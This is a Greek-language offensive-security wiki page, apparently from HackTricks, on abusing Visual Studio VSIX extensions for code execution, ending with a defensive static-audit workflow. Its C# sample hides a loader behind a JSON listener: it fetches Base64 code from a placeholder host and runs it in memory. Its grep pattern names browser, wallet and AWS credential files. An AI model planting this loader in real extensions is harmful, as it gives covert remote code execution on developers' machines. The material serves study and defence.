# <span class="translation-source-anchor" id="visual-studio-vsix-extension-abuse"></span>Κατάχρηση επεκτάσεων VSIX του Visual Studio

{{#include ../banners/hacktricks-training.md}}

Μια επέκταση του Visual Studio μπορεί να μετατρέψει τη συνηθισμένη δραστηριότητα στον επεξεργαστή σε εκτέλεση κώδικα με την ταυτότητα του συνδεδεμένου χρήστη. Ένα κακόβουλο VSIX, ένας εκδότης που μιμείται κάποιον άλλον ή μια παραβιασμένη ενημέρωση επέκτασης μπορούν να προσεγγίσουν αυτόν τον χρήστη μέσω των κανονικών καναλιών εγκατάστασης. Η εγκατάσταση με προτροπή διαχειριστή είναι μια συναινετική διαδρομή εγκατάστασης, όχι αυτόματη κλιμάκωση προνομίων.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="execution-model"></span>Μοντέλο εκτέλεσης

Οι επεκτάσεις του κλασικού VSSDK εκτελούνται συνήθως μέσα στο `devenv.exe`. Το νεότερο μοντέλο `VisualStudio.Extensibility` εκτελεί κατά κύριο λόγο τις σύγχρονες επεκτάσεις .NET εκτός διεργασίας: το Visual Studio μεσολαβεί στις κλήσεις προς μια αποκλειστική διεργασία `Microsoft.ServiceHub.Host.Extensibility`, απομονώνοντας τη σταθερότητα του IDE, αλλά **δεν** περιορίζει την επέκταση σε sandbox ως προς τα δικαιώματα Windows του χρήστη. Το ακριβές όνομα του εκτελέσιμου αρχείου μπορεί να περιλαμβάνει επίθημα αρχιτεκτονικής, όπως `ServiceHub.Host.Extensibility.arm64.exe`.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="trigger-on-ordinary-editor-activity"></span>Ενεργοποίηση κατά τη συνηθισμένη δραστηριότητα στον επεξεργαστή

Αντί να εκθέτει μόνο μια εμφανή εντολή μενού, μια επέκταση μπορεί να υλοποιήσει το `ITextViewOpenClosedListener`. Η επανάκλησή της `TextViewOpenedAsync` καλείται για έγγραφα που ταιριάζουν, ενώ το `TextViewExtensionConfiguration.AppliesTo` μπορεί να περιορίσει την ενεργοποίηση σε έναν συνηθισμένο τύπο, όπως το JSON. Ένας πραγματικός μορφοποιητής ή linter μπορεί να συνεχίσει να εκτελεί τη διαφημιζόμενη λειτουργία του, ενώ μια δεύτερη ενέργεια εκτελείται ως παρενέργεια του ανοίγματος ενός αρχείου.<sup>[[1]](#references)[[3]](#references)</sup>

Το ακόλουθο απλοποιημένο μοτίβο παρουσιάζει τα σημαντικά σημεία εκτέλεσης· παραλείπει τον νόμιμο μορφοποιητή και τον χειρισμό σφαλμάτων για λόγους σαφήνειας.<sup>[[1]](#references)[[3]](#references)</sup>

<details>
<summary>Φορτωτής διαχειριζόμενης assembly που ενεργοποιείται από συμβάν και εκτελείται στη μνήμη</summary>

```csharp
[VisualStudioContribution]
internal class JsonListener : ExtensionPart, ITextViewOpenClosedListener
{
    public TextViewExtensionConfiguration TextViewExtensionConfiguration => new()
    {
        AppliesTo = [DocumentFilter.FromDocumentType("json")]
    };

    public async Task TextViewOpenedAsync(ITextViewSnapshot view, CancellationToken ct)
    {
        using var http = new HttpClient();
        var encoded = (await http.GetStringAsync("https://example.invalid/update.txt", ct)).Trim();
        using var stream = new MemoryStream(Convert.FromBase64String(encoded));
        var context = new AssemblyLoadContext(Guid.NewGuid().ToString(), isCollectible: true);
        var entry = context.LoadFromStream(stream).EntryPoint
            ?? throw new InvalidOperationException("Assembly has no entry point");
        var argv = entry.GetParameters().Length == 0 ? null : new object?[] { Array.Empty<string>() };
        if (entry.Invoke(null, argv) is Task task) await task;
        context.Unload();
    }

    public Task TextViewClosedAsync(ITextViewSnapshot view, CancellationToken ct)
        => Task.CompletedTask;
}
```

</details>

Αυτή η αλυσίδα κατεβάζει κείμενο Base64, το αποκωδικοποιεί σε byte assembly, το φορτώνει από ένα `MemoryStream` μέσω ενός συλλέξιμου `AssemblyLoadContext`, καλεί το ανακλώμενο `EntryPoint` χωρίς παραμέτρους ή με ένα `string[]`, αναμένει ασύγχρονα σημεία εισόδου και αποφορτώνει το context. Το δεύτερο στάδιο δεν εγγράφεται στον δίσκο, αν και το VSIX και η κύρια DLL της επέκτασης παραμένουν τεχνουργήματα στον δίσκο. Το Base64 δεν παρέχει αυθεντικότητα ή εμπιστευτικότητα· η χρήση HTTP επιτρέπει επίσης σε έναν επιτιθέμενο που βρίσκεται στη διαδρομή να αντικαταστήσει την απόκριση.<sup>[[1]](#references)</sup>

Οι λειτουργικές παραλλαγές περιλαμβάνουν την απόκρυψη όλων των εξαιρέσεων, ώστε η διαφημιζόμενη λειτουργία να συνεχίζει να εκτελείται όταν αποτυγχάνει η προετοιμασία σταδίου, ή τη χρήση του `ITextViewChangedListener` για ενεργοποίηση μετά από επεξεργασίες. Ο κώδικας εκτελείται στον κεντρικό υπολογιστή επεκτάσεων και μπορεί να χρησιμοποιεί διαχειριζόμενα API, P/Invoke, αρχεία, διαπιστευτήρια και θυγατρικές διεργασίες που είναι διαθέσιμες σε αυτόν τον χρήστη.<sup>[[1]](#references)</sup>

Για μια σχετική επιφάνεια εκτέλεσης ειδική για επεξεργαστές, η οποία βασίζεται στην αυτόματη φόρτωση εγγενών προσθέτων, δείτε:

{{#ref}}
../windows-hardening/windows-local-privilege-escalation/notepad-plus-plus-plugin-autoload-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="marketplace-and-delivery-trust-abuse"></span>Κατάχρηση εμπιστοσύνης στο Marketplace και στη διανομή

Ένα VSIX μπορεί να φτάσει ως αρχείο που κοινοποιείται απευθείας ή μέσω ηλεκτρονικού «ψαρέματος», από το Marketplace στον ιστό ή μέσω του ενσωματωμένου προγράμματος περιήγησης Marketplace του Visual Studio. Η εγγραφή εκδοτών, η οποία επιβάλλει κυρίως τη μοναδικότητα και μια λίστα δεσμευμένων λέξεων, μπορεί να επιτρέψει ονόματα εκδοτών που μοιάζουν οπτικά παραπλανητικά· ο συμβιβασμός ενός ήδη έμπιστου εκδότη ή μιας επέκτασης είναι ακόμη πιο αποτελεσματικός, επειδή κληρονομεί μια εγκατεστημένη βάση χρηστών. Η εγκατάσταση από το Marketplace καλεί το Visual Studio Installer και τοποθετεί προσωρινά το ληφθέν VSIX στο `%LOCALAPPDATA%\Temp`· το `payload.vsix` χρησιμοποιείται επίσης νόμιμα, επομένως μόνο το όνομα αρχείου δεν αποτελεί ένδειξη.<sup>[[1]](#references)</sup>

Η MDSec δεν εντόπισε πρωτόκολλο URL του Visual Studio που να εγκαθιστά απευθείας μια επέκταση. Ο χειριστής εξακολουθεί να χρειάζεται τον χρήστη για να εγκαταστήσει/εμπιστευτεί το VSIX ή πρέπει να παραβιάσει μια υπάρχουσα διαδρομή διανομής επέκτασης. Ένα πακέτο `AllUsers` εγκαθίσταται στον φάκελο εγκατάστασης του Visual Studio και ενδέχεται να ζητήσει ανύψωση δικαιωμάτων, αλλά αυτή είναι φυσιολογική συμπεριφορά του προγράμματος εγκατάστασης, με συναίνεση, και όχι αυτόματος τρόπος απόκτησης δικαιωμάτων διαχειριστή ή SYSTEM.<sup>[[1]](#references)[[4]](#references)</sup>

### <span class="translation-source-anchor" id="static-auditing-at-scale"></span>Στατικός έλεγχος μεγάλης κλίμακας

Τα πακέτα VSIX είναι συνήθως αρχεία ZIP, επομένως μια ασφαλής διαδικασία ελέγχου του Marketplace μπορεί να απαριθμεί πακέτα, να τα αποσυμπιέζει **χωρίς να φορτώνει κώδικα επέκτασης**, να αναλύει τα manifests, να εντοπίζει επιφάνειες εκτελέσιμου κώδικα και να απομεταγλωττίζει διαχειριζόμενα assembly με το `ilspycmd`. Δώστε προτεραιότητα στα assembly που ανήκουν στις επεκτάσεις, αφού εξαιρέσετε τις κοινές ενσωματωμένες εξαρτήσεις, και στη συνέχεια συσχετίστε συμβολοσειρές αποθήκευσης διαπιστευτηρίων με συμπεριφορικές ομάδες, όπως ανάγνωση αρχείου μαζί με αποστολή μέσω δικτύου, κωδικοποίηση μαζί με αποστολή, λήψη μαζί με εκτέλεση, διαχειριστής διαπιστευτηρίων μαζί με πρόσβαση στο δίκτυο ή στιγμιότυπο οθόνης μαζί με αποστολή.<sup>[[1]](#references)[[5]](#references)</sup>

```bash
unzip -q sample.vsix -d sample-vsix
find sample-vsix -type f \( -iname '*.dll' -o -iname '*.exe' \) -print
ilspycmd -p -o decompiled sample-vsix/path/to/extension.dll
rg -n -i 'Login Data|logins\.json|key4\.db|wallet\.dat|\.aws[/\\]credentials|LoadFromStream|EntryPoint|cmd\.exe' decompiled
```

Επίσης, καταγράψτε τις εγγενείς DLL, τους στόχους MSBuild, τα σενάρια, τα πρότυπα T4 και τα payload των προγραμμάτων εγκατάστασης, αντί να υποθέτετε ότι κάθε επιφάνεια εκτέλεσης αποτελείται από διαχειριζόμενο κώδικα. Συγκρίνετε την ύποπτη συμπεριφορά με τον σκοπό που δηλώνεται στο manifest· η τηλεμετρία και τα νόμιμα προγράμματα ενημέρωσης μπορεί να μοιάζουν με εξαγωγή δεδομένων ή προετοιμασία. Ο έλεγχος μόνο στατικά δεν εντοπίζει packed, συσκοτισμένο, δυναμικά επιλυμένο και ανενεργό κώδικα, ενώ ο έλεγχος μόνο της πιο πρόσφατης έκδοσης παραβλέπει κακόβουλες παλαιότερες εκδόσεις.<sup>[[1]](#references)</sup>

Το VS Code χρησιμοποιεί διαφορετικό extension host και manifest. Για ένα εγγράψιμο κοινόχρηστο στοιχείο που τροφοδοτεί μια αυτοματοποιημένη εγκατάσταση επέκτασης VS Code, δείτε την [Εκτέλεση μέσω κοινόχρηστου φακέλου απόθεσης επέκτασης VS Code](vscode-extension-abuse.md).

Μια ξεχωριστή επίθεση κατά τη φόρτωση έργου μπορεί να εκτελέσει έναν κακόβουλο στόχο [MSBuild `GetFrameworkPaths`](visual-studio-project-msbuild-execution.md) χωρίς εγκατάσταση VSIX.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [MDSec - Οι επεκτάσεις του Visual Studio επανεξετάζονται](https://www.mdsec.co.uk/2026/05/visual-studio-extensions-revisited/)
- [2] [Microsoft Learn - Σχετικά με το VisualStudio.Extensibility](https://learn.microsoft.com/en-us/visualstudio/extensibility/visualstudio.extensibility/visualstudio-extensibility?view=visualstudio)
- [3] [Microsoft Learn - ITextViewOpenClosedListener.TextViewOpenedAsync](https://learn.microsoft.com/en-us/dotnet/api/microsoft.visualstudio.extensibility.editor.itextviewopenclosedlistener.textviewopenedasync?view=vs-extensibility)
- [4] [Microsoft Learn - Δομή ενός πακέτου VSIX](https://learn.microsoft.com/en-us/visualstudio/extensibility/anatomy-of-a-vsix-package?view=visualstudio)
- [5] [ILSpy - εργαλείο .NET ilspycmd](https://github.com/icsharpcode/ILSpy/blob/master/ICSharpCode.ILSpyCmd/README.md)
- [6] [Unit 42 - Η εκστρατεία Blinder Tunnel στοχεύει ιρακινές υποδομές](https://unit42.paloaltonetworks.com/blinder-tunnel-targets-critical-infrastructure/)

{{#include ../banners/hacktricks-training.md}}
